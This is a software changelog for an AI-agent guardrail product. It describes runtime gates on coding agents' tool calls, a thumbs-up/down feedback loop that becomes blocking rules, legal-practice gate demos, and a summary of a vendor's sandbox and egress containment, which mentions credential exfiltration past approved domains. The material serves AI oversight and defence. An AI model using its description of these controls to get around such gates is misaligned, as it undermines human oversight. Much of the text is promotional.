  Anthropic launched **Claude for Legal** on 2026-05-12 — 12 practice-area plugins (Commercial, Employment, Privacy, Corporate, AI Governance, ...), 20+ connectors (DocuSign, Ironclad, iManage, NetDocuments, LexisNexis, Thomson Reuters, Box, Everlaw, LSuite), Claude Opus 4.7 at **90.9% on Harvey's BigLaw Bench**. Available to all paid Claude customers as one-click installs into Word, Outlook, Cowork, and Projects.

  This is the most likely _"what about Anthropic's legal product?"_ question Matt Beekhuizen could raise at tomorrow's Greenberg Traurig pilot meeting. The page closes that gap with the honest framing: **Anthropic generates the legal action; ThumbGate learns from the attorney and gates the action.**

  Critically, this page leads with **ThumbGate's full feedback-to-enforcement loop**, not just the PreToolUse endpoint:
  1. **Capture** — attorney 👍/👎 on any AI answer (Claude for Legal draft, Cowork summary, conflict-check action, research citation)
  2. **Memory** — feedback record lands in local lesson DB (SQLite + LanceDB), wins/mistakes/edge cases all stored, vector-searchable
  3. **Rule promotion** — recurring 👎 patterns become deterministic prevention rules via Thompson Sampling; wins reinforce preferred routing
  4. **Enforcement** — promoted rules fire at PreToolUse before Claude's next proposed tool call, with artifact-level audit logs

  The loop is the product. The hook is the endpoint. This page is the first compare/\* page to lead with that framing explicitly — corrects a scope-narrowing pattern caught by the CEO in review.

  Ships:
  - `public/compare/anthropic-claude-for-legal.html` (~24 KB): 8-row scope comparison, dedicated "full ThumbGate loop" section, shared-architectural-insight section citing Anthropic's own published containment as endorsement of the deterministic-runtime-gate posture, dual-deploy story, 5 FAQ entries, 3 verified citations in schema.org. Sitemap priority **0.9** (same tier as `/ai-malpractice-prevention`) — this is a vertical-flagship comparison.
  - `src/api/server.js`: sitemap entry at priority 0.9.
  - `public/compare/{anthropic-containment,bumblebee,claude-code-hooks,oak-and-sparrow-gatekeeper,arcjet}.html`: each adds a related-card pointing at the new page.
  - `tests/public-static-assets.test.js`: route + schema + sitemap regression + 5-way cross-link discoverability test. Verifies the "full feedback loop" framing is in the rendered HTML.

  Anthropic's safety story for Claude for Legal is _"keep a human in the loop on decision making"_ — a workflow principle. Sullivan & Cromwell had that principle codified in policy when their associates filed hallucinated citations with a federal judge. The page draws the line: policies are not enforcement; a runtime gate that fires before the human is asked to approve is.

- b55ac98: site: head-to-head comparison page `/compare/anthropic-containment`

  Anthropic published ["How we contain Claude"](https://www.anthropic.com/engineering/how-we-contain-claude) on their engineering blog — a three-layer architecture (ephemeral gVisor containers for claude.ai, Seatbelt/bubblewrap OS sandboxes for Claude Code, hypervisor VMs for Claude Cowork, MITM egress proxy after credential exfiltration was discovered through approved domains, tool-output inspection before context insertion).

  That architecture is concretely published, citation-grade, and stops at the Anthropic product boundary. ThumbGate runs the same model at the IDE-agent layer where Anthropic's sandbox does not reach: Cursor, OpenAI Codex CLI, Google Gemini CLI, Sourcegraph Amp, Cline, OpenCode, Claude Desktop.

  Ships:
  - `public/compare/anthropic-containment.html` (~14 KB): comparison page in the existing `/compare/bumblebee` and `/compare/claude-code-hooks` style. Maps each of Anthropic's 5 published layers to where ThumbGate fits. Quotes their published architectural lessons verbatim (with attribution). `TechArticle` + `FAQPage` schema.org markup for LLM citation. Three "pick X for" guidance sections.
  - `tests/public-static-assets.test.js`: regression test for the route and schema-markup invariants.

  **Sitemap entry intentionally omitted from this PR.** Recent comparison-page PRs (#2336, #2339) added a `src/api/server.js` sitemap line and tripped SonarCloud's "new code" line-shift heuristic each time, requiring a follow-up fix commit. The page is still crawlable via internal `/compare/*` links and the robots.txt allowlist; sitemap inclusion can be batched in a separate PR that updates multiple paths in one shift.

  Strategic context: Anthropic's article is being cited heavily across the "AI agent safety" content surface this week. Same listicle authors that picked up Bumblebee will pick this up. Positions ThumbGate as the published-architecture-extended-to-IDE-agents play.

- b473a48: site: `/compare/arcjet` + monitor-vs-enforce callout on `/ai-malpractice-prevention`

  The New Stack's _"Who's monitoring the agents?"_ (Darryl K. Taft, Mar 2026) and _"The attack surface moved inside the agent. So did Arcjet."_ both ran without ThumbGate cited. The same publication that runs Sonar's AC/DC framework + Anthropic's containment architecture has been steadily covering agent-governance coverage in 2026 — and ThumbGate is absent from every single piece. **Arcjet specifically sits adjacent to our wedge** (TNS describes them as "WAF moved inside the agent"). A prospect that searches `ThumbGate vs Arcjet` currently gets nothing from us.

  This PR closes two gaps before tomorrow's Greenberg Traurig pilot meeting:

  **1. `/compare/arcjet`** (~12 KB) — same template as the four prior `/compare/*` pages. Positions Arcjet honestly as **runtime SDK in your application code** (Node, Python, Deno, Bun) protecting **inbound** HTTP traffic — bot detection, rate-limit, prompt-injection scoring, PII detection, Shield WAF rules — and ThumbGate as **PreToolUse hook inside the developer's AI coding agent** gating **outbound** tool calls before they fire. 8-row side-by-side scope table, "shared architectural insight" section (both products independently arrived at the same posture: deterministic gate, in-runtime, no LLM on the enforcement path), dual-deploy story for a regulated firm running both, 5 FAQ entries. TechArticle + FAQPage schema.org markup. Honest framing: not sponsored, not a partnership, will correct on issue report.

  **2. Monitor-vs-enforce callout above the live demos on `/ai-malpractice-prevention`** — single cyan-bordered callout pre-empting the "monitoring" frame Matt Beekhuizen may have pattern-matched ThumbGate into after reading TNS coverage: _"Agent observability tools log what your agent did. ThumbGate gates what your agent is about to do — runtime block before execution, not retrospective alert."_

  **3. `docs/marketing/blog-tns-monitor-vs-enforce-pitch.md`** — pitch email targeting Darryl K. Taft (not Jennifer Riggins; different author, different angle) as a follow-up to _"Who's monitoring the agents?"_ with the runtime-enforcement counter-framing. Distribution plan attached.

  Cross-link discovery graph updated: `/compare/{bumblebee,claude-code-hooks,anthropic-containment,oak-and-sparrow-gatekeeper}` now each back-link to `/compare/arcjet`, so a crawler that lands on any prior compare page reaches the new one.

  Sitemap entry at priority 0.85 alongside the four siblings. Regression tests added for route + schema invariants, sitemap, cross-link discovery, and the monitor-vs-enforce callout.

- 3190819: site: head-to-head comparison page `/compare/bumblebee`

  Perplexity open-sourced [Bumblebee](https://github.com/perplexityai/bumblebee) on 2026-05-23 — a read-only scanner that inventories MCP configs, editor extensions, browser extensions, and package lockfiles on developer endpoints. It is the first open-source scanner to treat MCP configuration files as a security surface.

  Bumblebee answers a discovery question (what is installed). ThumbGate answers an enforcement question (what should the installed agent be allowed to do). Same supply-chain category, different halves of the answer. The two compose cleanly with zero overlap.

  This page positions ThumbGate as the runtime-enforcement complement to Bumblebee's static inventory:
  - 9-row side-by-side feature table covering scope, timing, coverage, blocking, output format, distribution, platforms, license, and authorship.
  - Three "pick X for" sections that recommend installing both.
  - Integration story: how Bumblebee's NDJSON output can seed ThumbGate's agent-manager inventory + auto-generate gates from CVE-flagged components.
  - `TechArticle` + `FAQPage` schema.org markup so Perplexity / ChatGPT / Claude / Gemini can cite individual answers.
  - Honest framing: credits Perplexity, links to their repo and blog post, recommends `go install` and `bumblebee self-test` alongside `npx thumbgate init`.

  Strategic context: Bumblebee will get cited heavily in upcoming "AI agent safety" listicles because of Perplexity's brand authority. Riding alongside it in the same comparison content is the cheapest path to LLM-citation surface for ThumbGate, which the visibility audit confirmed is the binding constraint on inbound traffic.

- f09f882: site: head-to-head comparison page `/compare/claude-code-hooks`

  karanb192/claude-code-hooks currently ranks #1 on the buyer query "Claude Code safety pre-tool-use hooks npm package" — the exact query an npm/GitHub user searches before they discover ThumbGate. This PR ships a fair, fact-based comparison page that explains the scope difference (their local shell scripts vs our hosted sync + adapter matrix + dashboard) and links honestly to their repo.
  - `public/compare/claude-code-hooks.html`: full comparison page in the same style as the existing `/compare/heidi`, `/compare/mem0`, `/compare/speclock` pages. TechArticle + FAQPage schema.org markup so Perplexity/ChatGPT/Claude/Gemini can cite it. Honest framing — credits karanb192 explicitly and recommends installing both for the seed library.
  - `src/api/server.js`: sitemap entry added at priority 0.85.
  - `tests/public-static-assets.test.js`: regression tests for the route + sitemap inclusion.

  Targets the third-party listicle gap identified in the LLM-search visibility audit: ThumbGate is currently absent from every "best AI agent safety tools" comparison that LLMs retrieve from. Owning the head-to-head against the top-ranking competitor is the lowest-cost way to surface in those answers.

- e896235: site: head-to-head comparison page `/compare/oak-and-sparrow-gatekeeper`

  Joshua Johosky / Oak & Sparrow Systems Enterprise launched **Gatekeeper** publicly the week of 2026-05-25 — a browser-boundary input gate that blocks employees from leaking regulated data into commercial AI systems (ChatGPT, Microsoft Copilot, Google Gemini). 93 deontic rules harvested from HIPAA, FERPA, CCPA, COPPA, CPNI, PCI, FINRA, and the EU AI Act. Architectural philosophy: _"deterministic enforcement, no AI in the gate."_ That phrase is verbatim how ThumbGate has described itself for nine months.

  Gatekeeper is **not** a ThumbGate competitor. It's an adjacent product on a different layer:
  - Gatekeeper gates **what an employee types into a browser AI** before the data leaves the corporate network.
  - ThumbGate gates **what an AI coding agent is about to do** at the PreToolUse hook inside Claude Code, Cursor, Codex CLI, Gemini CLI, Amp, Cline, OpenCode, Claude Desktop.

  Same architectural insight (deterministic gate, runtime, no model in the path); different deployment surface. The honest positioning is _dual-deploy at regulated firms_: Gatekeeper for the workforce-input boundary, ThumbGate for the developer-action boundary.

  Ships:
  - `public/compare/oak-and-sparrow-gatekeeper.html` (~22 KB): comparison page in the same `/compare/{bumblebee,claude-code-hooks,anthropic-containment}` template. 8-row side-by-side scope table, "shared architectural insight" section, dual-deploy story scoped to a regulated law firm, 5 FAQ entries. `TechArticle` + `FAQPage` schema.org markup for LLM citation. Links to Oak & Sparrow's site and to `/ai-malpractice-prevention`.
  - `src/api/server.js`: sitemap entry at priority 0.85 alongside the three siblings.
  - `public/compare/anthropic-containment.html`, `public/compare/bumblebee.html`, `public/compare/claude-code-hooks.html`: each prepends a related-card pointing at the new page so a crawler that lands on any /compare/\* page reaches the gatekeeper one.
  - `tests/public-static-assets.test.js`: route + schema invariants, sitemap regression, and a cross-link discoverability test asserting the three prior pages link back.

  Strategic context: Gatekeeper has visible LinkedIn momentum behind it (Joshua's launch post sits at hundreds of engagements). Listicle authors covering "AI governance enforcement layer" this week will pick up both products. We want them to cite _both_ with the dual-deploy framing — not pick Gatekeeper and pass on ThumbGate because they're confused by overlapping language.

- efbc860: site: cross-link the three new /compare pages + add anthropic-containment to sitemap

  Verification on 2026-05-27 showed `/compare/anthropic-containment` (just shipped via #2340) had **zero discovery surface**: omitted from sitemap deliberately to dodge SonarCloud's line-shift heuristic, and no older `/compare/*` page linked back to it.

  This PR repairs the discovery surface in one shot:
  - `src/api/server.js`: adds `/compare/anthropic-containment` to the sitemap entries at priority 0.85, matching its sibling entries.
  - `public/compare/bumblebee.html`: prepends a related-card pointing at `/compare/anthropic-containment`.
  - `public/compare/claude-code-hooks.html`: prepends related-cards pointing at both `/compare/anthropic-containment` AND `/compare/bumblebee` (this page predates both and was previously the leaf node).
  - `tests/public-static-assets.test.js`: sitemap regression test for anthropic-containment + a cross-link discoverability test that asserts each newer page reaches the others.

  After this PR every recent /compare page is reachable both from sitemap.xml (crawlers) and from each other (LLM traversal). The cumulative LLM-citation surface now genuinely is three independent paths to ThumbGate's IDE-agent-firewall positioning instead of one well-connected pair and one orphan.

  Accepting the SonarCloud line-shift risk for the sitemap +1 line; the discovery upside outweighs another revert-cycle.

- cf6d835: docs(readme): cross-link to mac-yolo-safeguards as the OS-layer companion kit. ThumbGate handles token-layer governance (block repeated mistakes via thumbs-down). mac-yolo-safeguards handles OS-layer blast-radius (prevent Mac freeze when agents spawn runaway processes). Same author, both MIT, both no-telemetry. UTM-tagged to attribute click-through in mac-yolo-safeguards's GitHub traffic.
- ed15f97: Fix /dashboard demo path that silently halted on undefined globals. Adds a TG_TOKEN_SAVINGS browser shim (mirrors scripts/token-savings.js), a defensive renderTopBlockedGates stub, and `typeof Chart === 'undefined'` guards on the three chart renderers so missing chart.js CDN never breaks the demo. Production was affected — unit tests check static HTML only and the existing e2e tests use ?noauto, which bypassed loadDemo() entirely.
- d19582a: docs: minute-by-minute Greenberg Traurig demo script appended to implementation-notes memo

  Appends a time-blocked speaking script to `.claude/implementation-notes/2026-05-28-gt-meeting.md` so Igor opens one file at 2:55pm and runs the 30-minute demo on autopilot.

  Contents: 90-second Sullivan & Cromwell opener (verbatim), three live-demo walkthrough scripts with exact paste-text and click sequences, four-minute "why this is different" segment, five-minute pilot-mechanics ask, two-minute procurement-pack handoff, Q&A with three pre-baked verbatim ≤50-word answers, the post-call recap email template, and a "things to NOT do during the demo" checklist.

  No public-surface change. Pure docs.

- e63364b: site: add live UPL / Conflict / Egress gate simulators to the Legal AI page

  Three interactive simulators on `/ai-malpractice-prevention`:
  - UPL Gate: detects advice-shaped output from non-attorney sources, shows the corrective hand-off and full audit log.
  - Conflict Gate: cross-references a party name against a sample adverse-parties list with realistic block/clear results.
  - Egress Gate: detects privilege markers in outbound payloads and shows the in-tenant LLM redirect.

  All three use the same deterministic PreToolUse logic that runs in production — no LLM calls on the enforcement path. Gives law-firm pilot prospects a hands-on "this is what protection actually feels like" moment during the walkthrough.

  Re-implements the value of PR #2292 on top of current main (the original branch was 4 days behind and would have regressed the page's recent SEO + copy work).

- ed15f97: Greenberg Traurig walkthrough prep: legal-intake gate patterns now case-insensitive on "[Yy]ou should file..." UPL phrasing and accept both "missing disclaimer" and "disclaimer=missing" orderings. Dashboard demo persona updated to "Jamie M., Partner · Litigation Intake" and forecast figures rescaled to BigLaw-pilot credibility ($84K booked + $32K incremental). Adds pattern-proof and zero-egress-proof scripts plus 25-minute talk track under docs/demo/.
- 6846e6d: Harden the Greenberg Traurig walkthrough proof by making the zero-egress demo script use a reliable env-var-backed Node invocation and aligning the internal call script with the live legal AI governance pilot offer.
- 5ea6d90: Expose the Pro checkout path above the fold on the homepage and emit canonical revenue analytics for paid CTA clicks.
- 8b54490: site: `/learn/ac-dc-runtime-enforcement` — plug ThumbGate into Sonar's AC/DC framework

  Sonar published the Agent Centric Development Cycle (**AC/DC** — Guide → Generate → Verify → Solve) earlier this year and The New Stack covered it as the framework engineering leaders should reach for when adopting AI coding agents at scale. The framework is real, sticky, and starting to anchor "agentic SDLC governance" listicle coverage this week.

  AC/DC governs **what an agent writes** (Verify is static analysis on committed code — Sonar's product surface). It does not name a stage for **what an agent does** — the runtime actions (shell, file writes, MCP calls, git operations, outbound network) that happen between Generate and the next Guide loop and produce no committed source code for Verify to inspect. That's the gap a PreToolUse runtime enforcement layer fills.

  Strategic posture: extend Sonar's framework with the missing fifth stage, don't compete with it. Same pattern as `/compare/anthropic-containment` (which extends Anthropic's published containment model to non-Claude IDE agents).

  Ships:
  - `public/learn/ac-dc-runtime-enforcement.html` (~16 KB): maps each AC/DC stage to where runtime enforcement plugs in. Two-layer deployment story for an AC/DC team. `TechArticle` + `FAQPage` schema.org markup with `citation` field pointing at Sonar's blog post and The New Stack article — gives LLMs the inbound provenance trail. 5 FAQ entries. Buyer-demo script. Sales line.
  - `src/api/server.js`: sitemap entry at priority 0.85 alongside `/learn/background-agent-control-layer`.
  - `public/learn/background-agent-control-layer.html`: adds the new page to its Related section so the most-trafficked /learn page back-links to it.
  - `tests/public-static-assets.test.js`: route + schema invariants, sitemap regression, cross-link discoverability test.
  - `docs/marketing/blog-acdc-runtime-enforcement-gap.md`: blog post draft + LinkedIn variant + distribution plan (5-day rollout) targeting The New Stack as a guest-post follow-up to their AC/DC piece.

  Why the citation field matters: AC/DC will be cited frequently this quarter as listicles get refreshed. The schema.org `citation` field on our TechArticle gives LLMs (Perplexity, Gemini Deep Research, ChatGPT, Grok) a structured reason to surface ThumbGate when someone asks "how do I extend AC/DC for runtime governance?" — without us having to be in the source listicle Sonar's framework was named in.

- cb8197c: site: `/learn/feedback-loop-vs-decision-layer` — anchor the full-loop scope correction

  Permanent /learn page anchoring the CEO scope correction from 2026-05-27: ThumbGate is a four-stage feedback-to-enforcement loop, NOT a PreToolUse hook with feedback bolted on. Captures the canonical framing once so every future compare/blog/learn piece can cite a single canonical reference.

  The page makes three structural points:
  1. **Decision-layer governance** (prompt rules, AI judge models, "human in the loop" workflow principles, RLHF) is necessary but not sufficient — Sullivan & Cromwell had every form and still got sanctioned.
  2. **Action-layer enforcement alone** (a static rule set fired at PreToolUse) is necessary but not sufficient either — generic rules don't encode YOUR team's incidents.
  3. **The loop is the product**: Capture (👍/👎 on any AI answer) → Memory (local SQLite + LanceDB) → Rule promotion (Thompson Sampling) → Enforcement (PreToolUse hook). The hook is one stage of four.

  Also includes a direct comparison vs RLHF: where the change lives, who controls it, how many examples to shift behavior, what happens at model upgrade, auditability. ThumbGate's loop wins on every row when the buyer's question is "how do I keep MY team's safety posture across model changes."

  Self-contained content, no commercial confirmations required, no public-API change. Adds 1 new HTML file + sitemap entry + cross-link from /learn/background-agent-control-layer + regression test + this changeset.

- e2450dc: Align the legal AI post-deploy sentinel with the current page headline.
- 3a53242: Add legal-intake demo data for Greenberg Traurig pilot walkthrough
- 2ec241d: Fix hosted OpenAPI spec delivery by copying the canonical OpenAPI directory into the runtime image and keeping source-checkout fallback paths.
- a32e6d0: Fix IDE plugins, add enterprise positioning to README, fix legal page nav
- cc33735: Add customer-scoped Pro lesson sync endpoints and CLI push/pull commands.
- 47cf930: Tighten Free limits and reposition CLI upgrade prompts around hosted Pro sync across machines, CI, containers, and agent runtimes.
- 5f5f255: Tighten free-to-paid conversion boundaries, add first-party visitor journey summaries to the operator telemetry export, and strengthen AI-search discovery metadata.
- fcee825: Add a manual revenue truth audit workflow and tighten the homepage offer router so buyers can choose Pro, workflow intake, or free evaluation without CTA overload.
- f0411a6: site: `/ai-malpractice-prevention` Sullivan & Cromwell opener + Greenberg Traurig procurement pack skeleton

  Last-mile demo prep before the 2026-05-28 3pm Greenberg Traurig pilot meeting with Matt Beekhuizen (Chief Pricing & Innovation Officer). Two items the demo-research memo flagged as `<12-hour HIGH priority`:
  1. **Above-the-fold "Why this matters now" callout on `/ai-malpractice-prevention`** — amber-bordered banner citing the canonical 2026 legal-AI hallucination incident: Sullivan & Cromwell apologized to a federal judge for AI-hallucinated citations **despite** policies, mandatory training, and verification requirements. Gordon Rees same problem on a bankruptcy filing. Damien Charlotin's public database now catalogs **1,369+ rulings**. Anchor sentence: _"The firms with policies still got sanctioned. Policies are not enforcement. A runtime gate is."_ This pre-empts the dominant 2026 buyer objection ("we have policies already") in 60 seconds.

  2. **`docs/marketing/greenberg-traurig-procurement-qa.md`** — 10-question procurement Q&A skeleton with explicit `[CEO TO CONFIRM]` placeholders for SOC 2 status, BAA capability, IP/hallucination indemnification, pilot pricing, post-pilot pricing. Verified-answer language drafted for data retention, DPIA template (EU AI Act), 90-day audit-log evidence (citing the downloadable audit JSON shipped in PR #2349), and sandbox-without-gatekeeper. The file intentionally stays a docs/ file (not a public surface) until CEO resolves the commercial placeholders.

  No public-API or behavior change. The S&C callout is content-only (HTML insertion into existing `<header class="hero">`). The procurement Q&A is a docs file with no route or sitemap entry.

## 1.23.1

### Patch Changes

- [#2313](https://github.com/IgorGanapolsky/ThumbGate/pull/2313) [`6c2647d`](https://github.com/IgorGanapolsky/ThumbGate/commit/6c2647dbc93d9f4c6823e0debd759f7c2e1ce02b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add CLI value receipts after feedback capture and stats so installers see stored proof, next proof commands, and tracked Pro or Team upgrade paths at the moment value is created.

- [#2297](https://github.com/IgorGanapolsky/ThumbGate/pull/2297) [`a127dc6`](https://github.com/IgorGanapolsky/ThumbGate/commit/a127dc6df11589ecf2bc7ed23ece618ac1d1f566) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Position ThumbGate as deterministic, inspectable prevention instead of black-box native thumbs or vendor memory, and update the Pro buyer path with audit-loop proof copy.

- [#2296](https://github.com/IgorGanapolsky/ThumbGate/pull/2296) [`6da4d87`](https://github.com/IgorGanapolsky/ThumbGate/commit/6da4d876708f01b0009fcc4ec4a3255ce431e177) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Tighten the law-firm AI intake pilot page with a visual control-flow asset and add the route to post-deploy marketing verification.

- [#2313](https://github.com/IgorGanapolsky/ThumbGate/pull/2313) [`6c2647d`](https://github.com/IgorGanapolsky/ThumbGate/commit/6c2647dbc93d9f4c6823e0debd759f7c2e1ce02b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Sharpen the legal AI pilot page for law-firm innovation and risk buyers with conservative pre-execution-control positioning, preloaded ground-truth pilot inputs, and a 25-minute walkthrough CTA.

- [#2295](https://github.com/IgorGanapolsky/ThumbGate/pull/2295) [`ce44ea6`](https://github.com/IgorGanapolsky/ThumbGate/commit/ce44ea60db4e6421dd83c50effd347982d95c7e1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Sharpen the law-firm AI intake pilot page with safer buyer-facing governance language, preloaded rule-pack positioning, demo storyboard, and meeting agenda for enterprise legal innovation review.

## 1.23.0

### Minor Changes

- [#2282](https://github.com/IgorGanapolsky/ThumbGate/pull/2282) [`47d2d6c`](https://github.com/IgorGanapolsky/ThumbGate/commit/47d2d6c5f63fea7165640f724755bd5c16746dc7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(landing): `/agents-cost-savings` — FinOps-for-AI positioning page

  New marketing surface positioning ThumbGate as the _prevention_ layer for
  AI agent spend, distinct from the _reporting_ layer that Finout, Helicone,
  Vantage, and the new "AI FinOps Assistant" wave occupy.

  The page anchors on a real number (the output of the new `thumbgate cost`
  CLI shipped alongside) and a prevention-vs-reporting comparison table.
  Composes with `/codex-enterprise` (the Dell-distribution landing) and
  `/agent-manager` (the role-level framing) as a three-page enterprise
  positioning surface.
  - New file: `public/agents-cost-savings.html`
  - Route: `/agents-cost-savings` + `/agents-cost-savings.html` via
    `servePublicMarketingPage` (UTM attribution + `pageType: agents_cost_savings` telemetry)
  - Sitemap entry at priority 0.85
  - 3 new route/HEAD/sitemap tests in `tests/public-static-assets.test.js`
  - Added to `package.json` `files` whitelist so it ships with the npm bundle

  Honest scope: this is SEO + reply-to-pitch positioning, not a feature.
  Won't generate revenue tomorrow. Will give ThumbGate-curious buyers who
  get a Finout / Helicone email a frame for "we prevent, they report."

- [#2291](https://github.com/IgorGanapolsky/ThumbGate/pull/2291) [`1968ed1`](https://github.com/IgorGanapolsky/ThumbGate/commit/1968ed1eed44e43909c34b3b84ea2bd46225f619) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(landing): /ai-malpractice-prevention — legal-vertical positioning page

  New marketing surface positioning ThumbGate for law firms specifically.
  Built 2026-05-21 in response to a warm-lead conversation with Greenberg
  Traurig (Matt Beekhuizen, Chief Pricing & Innovation Officer; demo 2026-05-28).

  The page covers the three failure modes ThumbGate prevents in legal:
  - **Unauthorized practice of law** (Rule 5.5) — AI intake bot giving
    outcome-shaped responses
  - **Missed conflicts** (Rules 1.7/1.9/1.10) — adverse-party cross-matter
    contamination
  - **Privilege breach** (Rule 1.6) — privileged content sent to non-approved
    LLM processors

  Plus a compliance map to ABA Formal Op. 512 (Jul 2024), three concrete
  scenarios with before/after framing, the on-prem/in-tenant deployment
  story, and CPO-flavored framing on AFA reserve cost (the pricing-function
  angle that resonates with Innovation/Pricing buyers inside firms, not
  just GCs).

  Reusable for any law-firm outreach — written in operator vocabulary
  (vetting overhead, tool heterogeneity, reserve cost) rather than
  Model-Rule-grandstand vocabulary, so it lands with the Chief Pricing &
  Innovation Officer who's actually the buyer at most firms.

  Changes:
  - `public/ai-malpractice-prevention.html` (~290 LOC)
  - `src/api/server.js` — route + sitemap entry at priority 0.9 (highest
    single page — legal-vertical TAM is large)
  - `package.json` — added to files whitelist
  - `tests/public-static-assets.test.js` — +3 route/HEAD/sitemap tests
    with content assertions (UPL, privilege, conflict, ABA Formal Op
    locked in)
  - `tests/package-boundary.test.js`, `tests/public-bundle-ratchet.test.js`,
    `tests/public-core-boundary.test.js` — sister-bumped file ratchet
    261 → 262

  Companion private materials (NOT shipped):
  - `.thumbgate/sales/2026-05-28-greenberg-traurig-prep.md` — demo
    prep, applies Voss + Camp negotiation frameworks
  - `.thumbgate/sales/demo-script-greenberg-traurig.md` — minute-by-minute
    demo flow

- [#2281](https://github.com/IgorGanapolsky/ThumbGate/pull/2281) [`5bd341c`](https://github.com/IgorGanapolsky/ThumbGate/commit/5bd341cc673575cb4f143e45d91bfb33f4eb3272) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(cli): add `thumbgate cost` to surface $ saved by gate blocks

  Wires the existing `scripts/token-savings.js` (already used by the
  dashboard) into a CLI subcommand so users can see — in plain dollars —
  what their PreToolUse gates are worth without leaving the terminal.

  ```
  $ thumbgate cost

  💰 ThumbGate cost-savings — cumulative
  ──────────────────────────────────────────────────
    Tool calls blocked : 247
    Tool calls warned  : 12
    Tool calls passed  : 3,401
    Top blocker        : no-mocked-db (138 blocks)

    Tokens you did NOT spend
      Input  : 494K
      Output : 148K
      Total  : 642K

    Estimated $ saved  : $3.95
  ```

  Flags: `--json` for machine output, `--stats <path>` to point at a
  non-default `gate-stats.json`, `--mix <json>` to override the Sonnet-heavy
  default model blend. Aliased as `savings` and `costs`.

  Positioning: the 2026 wave of "FinOps for AI agents" tools (Finout, etc.)
  _reports_ on agent spend. ThumbGate _prevents_ it. This subcommand makes
  that value visible in dollars to the operator without integrating a
  separate FinOps platform.

  10 unit tests in `tests/cost-cli.test.js` cover arg parsing, missing/present
  stats files, the no-data friendly message, and top-blocker selection.

- [#2279](https://github.com/IgorGanapolsky/ThumbGate/pull/2279) [`e19b393`](https://github.com/IgorGanapolsky/ThumbGate/commit/e19b393abb2cda92c3c60639a23fde0e16ea0ed9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(gates-engine): free-tier daily block cap (10/day) — deny → warn + upgrade CTA after limit
  feat(gates-engine): Pro CTA in deny output after 5+ total blocks
  feat(cli): `thumbgate trial` command showing trial status + upgrade path
  feat(cli): global --help interceptor for 14 subcommands
  feat(cli): UTM-tracked checkout URLs + improved limitNudge with usage context
  feat(telemetry): sessionId + clientType in CLI pings for user-level analytics
  feat(server): active user metrics (activeInstalls, uniqueSessions) on /v1/metrics/real

### Patch Changes

- [#2283](https://github.com/IgorGanapolsky/ThumbGate/pull/2283) [`1bccc2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/1bccc2c60845f207a4d1c8ff1af914d34c0ac49c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(site): broken link audit — correct llm-context.md paths in 43 HTML files, fix dead pricing anchor, add 404 catch-all, add /go/team /go/checkout /go/trial shortlinks

- [#2293](https://github.com/IgorGanapolsky/ThumbGate/pull/2293) [`5c4e0eb`](https://github.com/IgorGanapolsky/ThumbGate/commit/5c4e0eb1a507fb1163182bfe00a07f97a90dc830) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add first-party telemetry counters for ThumbGate GPT Action calls so ChatGPT usage can be measured separately from GPT link opens.

- [#2287](https://github.com/IgorGanapolsky/ThumbGate/pull/2287) [`a15f8c1`](https://github.com/IgorGanapolsky/ThumbGate/commit/a15f8c1cf3fa6991b0670e62ea0a2f1977ccc7cd) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(checkout): add email capture to checkout interstitial

  The checkout interstitial now collects the visitor's email before
  redirecting to Stripe Checkout. Previously the "Pay $19/mo" button was
  a plain anchor — visitors who abandoned Stripe were lost with no way to
  follow up. The form pre-fills the Stripe receipt email and fires a
  telemetry beacon on submit so the email is captured even if the visitor
  never completes payment.

  Side-effect: the confirm=1 trigger moved from a crawlable `<a>` to a
  `<form>` hidden input, which is inherently bot-safe (crawlers don't
  submit forms) and eliminates the zombie-session vector more cleanly than
  the previous `rel="nofollow"` approach.

- [#2278](https://github.com/IgorGanapolsky/ThumbGate/pull/2278) [`9981fd3`](https://github.com/IgorGanapolsky/ThumbGate/commit/9981fd37a329bfc9c9a724e37390db182db1a795) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(tests): respect `HOME`/`USERPROFILE` env-override in `scripts/pro-local-dashboard.js`

  `isCreatorDev`, `hasDevOverride`, `getLicenseDir`, and `getLicensePath` now
  fall back to `process.env.HOME || process.env.USERPROFILE || os.homedir()`
  instead of jumping straight to `os.homedir()`. This means tests that try to
  isolate filesystem state by setting `HOME` to a tmpdir actually get isolated
  — previously the dev-bypass / license-path lookups silently used the
  developer's real home directory and pulled in local config, causing
  "passes locally / flakes in CI" failures in `tests/cli.test.js`.

  Companion test change: `tests/cli.test.js` adds `THUMBGATE_DEV_SECRET`,
  `THUMBGATE_DEV_BYPASS`, and `THUMBGATE_DEV_KEY` to the env-isolation list
  so developer dev-mode bypasses can't leak into the test runtime either.

  No behavior change for end users — purely tightens test isolation around
  the existing dev-mode escape hatches.

- [#2286](https://github.com/IgorGanapolsky/ThumbGate/pull/2286) [`6ee6386`](https://github.com/IgorGanapolsky/ThumbGate/commit/6ee63863f258a68dd2e852bf9631fb1a40b0f7f1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(api): /health no longer kills the container over a missing buildSha

  The /health endpoint previously returned HTTP 503 if any of three checks
  failed — including a missing `BUILD_METADATA.buildSha`. Railway treats
  503 as a healthcheck failure → sends SIGTERM → container exits →
  restart-policy budget exhausts → outage.

  This exact failure mode took prod down 2026-05-21 18:21Z → 19:30Z
  (~70 min) after the THUMBGATE_BUILD_SHA env var was cleaned up earlier
  in the day. A telemetry gap is not a service outage; the container still
  serves requests fine when buildSha is empty.

  Tiered failure classification:
  - **service-failing** (feedback dir unwritable, hosted-config appOrigin
    missing) → HTTP 503 + status: 'failing'. Container should be replaced.
  - **telemetry-degraded** (buildSha missing) → HTTP 200 + status: 'degraded'
    - `degraded: true` flag. Container stays alive; monitors see the gap.

  Every check now carries a `severity` field so downstream monitors can
